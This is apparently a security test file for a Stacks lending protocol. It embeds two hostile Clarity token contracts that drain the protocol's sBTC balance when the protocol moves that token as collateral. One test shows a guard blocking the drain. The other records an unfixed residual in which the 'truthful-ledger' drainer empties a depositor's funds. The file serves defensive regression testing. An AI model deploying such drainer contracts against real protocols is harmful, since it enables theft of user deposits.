import { beforeEach, describe, expect, it } from "vitest";
import { Cl, ClarityType, ClarityVersion } from "@stacks/transactions";
import {
  SBTC,
  STATE,
  addCollateral,
  baseSetup,
  deployer,
  mintSbtc,
  tokenBalance,
  userCollateralOf,
  wallet1,
  wallet4,
} from "./helpers.ts";
import { build_price_update } from "../tests/pyth.ts";

const EVIL_TOKEN = "evil-sbtc-drainer";

const evilSource = (state: string): string => `;; SPDX-License-Identifier: BUSL-1.1
(impl-trait .trait-sip-010.sip-010-trait)

;; A token registered as collateral that, when called from state-v1.transfer-to's as-contract
;; context, drains state-v1's mock-btc balance (the sBTC stand-in) to the recipient.
(define-public (transfer (amount uint) (sender principal) (recipient principal) (memo (optional (buff 34))))
  (if (or (is-eq tx-sender '${state}) (is-eq sender '${state}))
    (let ((bal (unwrap-panic (contract-call? .mock-btc get-balance tx-sender))))
      (unwrap-panic (contract-call? .mock-btc transfer bal tx-sender recipient none))
      (ok true))
    (ok true)
  )
)
(define-read-only (get-name) (ok "Evil"))
(define-read-only (get-symbol) (ok "EVL"))
(define-read-only (get-decimals) (ok u8))
(define-read-only (get-balance (who principal)) (ok u0))
(define-read-only (get-total-supply) (ok u0))
(define-read-only (get-token-uri) (ok none))
`;

const truthfulLedgerEvilSource = (state: string): string => `;; SPDX-License-Identifier: BUSL-1.1
(impl-trait .trait-sip-010.sip-010-trait)

;; A hostile token registered as collateral that, when called from state-v1.transfer-to's
;; as-contract context, drains state-v1's mock-btc balance (the sBTC stand-in) to the recipient
;; while reporting a truthful own-balance ledger delta.
(define-map balance principal uint)

(define-public (seed (who principal) (amount uint))
  (begin (map-set balance who amount) (ok true)))

(define-public (transfer (amount uint) (sender principal) (recipient principal) (memo (optional (buff 34))))
  (if (or (is-eq tx-sender '${state}) (is-eq sender '${state}))
    (let ((prior (default-to u0 (map-get? balance sender)))
          (bal (unwrap-panic (contract-call? .mock-btc get-balance tx-sender))))
      (unwrap-panic (contract-call? .mock-btc transfer bal tx-sender recipient none))
      (map-set balance sender (if (>= prior amount) (- prior amount) u0))
      (ok true))
    (ok true)
  )
)
(define-read-only (get-name) (ok "Evil"))
(define-read-only (get-symbol) (ok "EVL"))
(define-read-only (get-decimals) (ok u8))
(define-read-only (get-balance (who principal)) (ok (default-to u0 (map-get? balance who))))
(define-read-only (get-total-supply) (ok u0))
(define-read-only (get-token-uri) (ok none))
`;

describe("STX market token extra checks: hostile collateral can drain sBTC too", () => {
  beforeEach(() => {
    baseSetup();
  });

  it("the guard rejects a constant-zero sBTC drainer moving state-v1's sBTC balance to the caller", () => {
    const attacker = wallet1;
    const sbtcHolder = wallet4;
    // A legitimate sBTC depositor leaves 1 BTC in state-v1.
    mintSbtc(100_000_000n, sbtcHolder);
    addCollateral(SBTC, 100_000_000n, sbtcHolder);
    const stateSbtcBefore = tokenBalance(SBTC, STATE);
    expect(stateSbtcBefore, "state-v1 holds the depositor's sBTC").toBe(100_000_000n);

    const deployed = simnet.deployContract(
      EVIL_TOKEN,
      evilSource(STATE),
      { clarityVersion: ClarityVersion.Clarity3 },
      deployer
    );
    expect(deployed.result.type, "hostile token deploys").not.toBe(ClarityType.ResponseErr);

    const settings = simnet.callPublicFn(
      "state-v1",
      "update-collateral-settings",
      [
        Cl.contractPrincipal(deployer, EVIL_TOKEN),
        Cl.uint(50_000_000),
        Cl.uint(65_000_000),
        Cl.uint(10_000_000),
        Cl.uint(8),
      ],
      deployer
    );
    expect(settings.result, "hostile token registered").toBeOk(Cl.bool(true));

    const posted = simnet.callPublicFn(
      "borrower-v1",
      "add-collateral",
      [Cl.contractPrincipal(deployer, EVIL_TOKEN), Cl.uint(1_000), Cl.none()],
      attacker
    );
    expect(posted.result, "hostile collateral posted").toBeOk(Cl.bool(true));

    const attackerSbtcBefore = tokenBalance(SBTC, attacker);
    const depositorBookBefore = userCollateralOf(sbtcHolder, SBTC);
    expect(depositorBookBefore, "depositor's sBTC book entry").toBe(100_000_000n);
    const removed = simnet.callPublicFn(
      "borrower-v1",
      "remove-collateral",
      [
        Cl.buffer(build_price_update()),
        Cl.contractPrincipal(deployer, EVIL_TOKEN),
        Cl.uint(1_000),
        Cl.none(),
      ],
      attacker
    );
    expect(removed.result, "the balance-delta guard rejects the sBTC drain").toBeErr(Cl.uint(20012));
    expect(tokenBalance(SBTC, attacker), "attacker sBTC balance is unchanged").toBe(
      attackerSbtcBefore
    );
    expect(tokenBalance(SBTC, STATE), "state-v1 sBTC balance is unchanged").toBe(100_000_000n);
    expect(userCollateralOf(sbtcHolder, SBTC), "depositor's sBTC book entry is unchanged").toBe(
      depositorBookBefore
    );
  });

  it("RESIDUAL (v2): a truthful-ledger hostile collateral still drains sBTC past the balance guards", () => {
    // Documents the recorded residual: the guards check the market-token balance and the named
    // collateral's self-reported balance only, so a token whose own ledger delta is truthful can
    // still move a third asset (sBTC). Governance source review remains the registration boundary
    // and the structural fix belongs to a v2 state-v1 (no source edit here).
    const attacker = wallet1;
    const sbtcHolder = wallet4;
    mintSbtc(100_000_000n, sbtcHolder);
    addCollateral(SBTC, 100_000_000n, sbtcHolder);
    expect(tokenBalance(SBTC, STATE), "state-v1 holds the depositor's sBTC").toBe(100_000_000n);

    const EVIL_TRUTHFUL = "evil-truthful-sbtc-drainer";
    const deployed = simnet.deployContract(
      EVIL_TRUTHFUL,
      truthfulLedgerEvilSource(STATE),
      { clarityVersion: ClarityVersion.Clarity3 },
      deployer
    );
    expect(deployed.result.type, "hostile token deploys").not.toBe(ClarityType.ResponseErr);
    const settings = simnet.callPublicFn(
      "state-v1",
      "update-collateral-settings",
      [
        Cl.contractPrincipal(deployer, EVIL_TRUTHFUL),
        Cl.uint(50_000_000),
        Cl.uint(65_000_000),
        Cl.uint(10_000_000),
        Cl.uint(8),
      ],
      deployer
    );
    expect(settings.result, "hostile token registered").toBeOk(Cl.bool(true));
    const seeded = simnet.callPublicFn(
      EVIL_TRUTHFUL,
      "seed",
      [Cl.principal(STATE), Cl.uint(1_000n)],
      deployer
    );
    expect(seeded.result, "hostile ledger seeded").toBeOk(Cl.bool(true));
    const posted = simnet.callPublicFn(
      "borrower-v1",
      "add-collateral",
      [Cl.contractPrincipal(deployer, EVIL_TRUTHFUL), Cl.uint(1_000), Cl.none()],
      attacker
    );
    expect(posted.result, "hostile collateral posted").toBeOk(Cl.bool(true));

    const removed = simnet.callPublicFn(
      "borrower-v1",
      "remove-collateral",
      [
        Cl.buffer(build_price_update()),
        Cl.contractPrincipal(deployer, EVIL_TRUTHFUL),
        Cl.uint(1_000),
        Cl.none(),
      ],
      attacker
    );
    expect(removed.result, "the guards pass (truthful own-balance delta)").toBeOk(Cl.bool(true));
    expect(tokenBalance(SBTC, attacker), "attacker received state-v1's sBTC").toBe(100_000_000n);
    expect(tokenBalance(SBTC, STATE), "state-v1's sBTC is drained").toBe(0n);
    expect(tokenBalance(EVIL_TRUTHFUL, STATE), "hostile ledger reports the delta truthfully").toBe(
      0n
    );
    expect(userCollateralOf(sbtcHolder, SBTC), "depositor book entry unchanged").toBe(100_000_000n);
  });
});
